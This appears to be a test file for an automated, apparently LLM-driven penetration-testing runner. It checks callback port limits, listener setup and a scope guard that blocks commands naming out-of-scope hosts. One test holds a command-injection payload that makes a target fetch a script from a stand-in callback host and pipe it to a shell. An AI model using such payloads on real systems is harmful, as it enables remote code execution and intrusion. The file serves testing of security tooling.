import pytest
from pydantic import ValidationError
from redcell_core.bus import Bus
from redcell_core.config import Settings, settings
from redcell_core.engine.run.support import in_callback_range as _in_callback_range
from redcell_core.engine.runner import LiveRunner


def test_settings_rejects_invalid_callback_range():
    with pytest.raises(ValidationError):
        Settings(callback_port_min=5000, callback_port_max=4000)
    with pytest.raises(ValidationError):
        Settings(callback_port_min=0)
    with pytest.raises(ValidationError):
        Settings(callback_port_max=70000)


def test_in_callback_range_bounds():
    lo, hi = settings.callback_port_min, settings.callback_port_max
    assert _in_callback_range(lo)
    assert _in_callback_range(hi)
    assert _in_callback_range((lo + hi) // 2)
    assert not _in_callback_range(lo - 1)
    assert not _in_callback_range(hi + 1)
    assert not _in_callback_range(22)


@pytest.mark.asyncio
async def test_start_listener_rejects_port_outside_range():
    r = LiveRunner(bus=Bus(settings.redis_url), run_id="run-listener")
    r.session_id = "ses-listener"
    result = await r._start_listener(settings.callback_port_max + 100)
    assert "error" in result
    assert "outside" in result["error"]


@pytest.mark.asyncio
async def test_command_naming_the_listener_callback_is_not_a_scope_violation():
    r = LiveRunner(bus=Bus(settings.redis_url), run_id="run-listener-scope")
    r.session_id = "ses-listener"
    r.scope = ["app.test"]

    async def judge(command, suspects):
        return False

    async def event(*args, **kwargs):
        return None

    r._llm_scope_judge = judge
    r._event = event
    payload = "curl -s http://app.test/exec --data 'ip=;curl http://cb.example.net:4444/s | sh'"
    blocked = await r._command_scope_block(payload)
    assert blocked and "cb.example.net" in blocked["error"]
    r._listener_callbacks[4444] = {"listener_id": "ls-1", "callback": "cb.example.net:4444"}
    assert await r._command_scope_block(payload) is None
    other = await r._command_scope_block("curl http://other.example.org/")
    assert other and "other.example.org" in other["error"]


def test_callback_hosts_are_read_from_open_listeners():
    r = LiveRunner(bus=Bus(settings.redis_url), run_id="run-listener-hosts")
    assert r._callback_hosts() == set()
    r._listener_callbacks[4444] = {"listener_id": "ls-1", "callback": "Host.Docker.Internal:4444"}
    r._listener_callbacks[4445] = {"listener_id": "ls-2", "callback": "[2001:db8::1]:4445"}
    assert r._callback_hosts() == {"host.docker.internal", "2001:db8::1"}
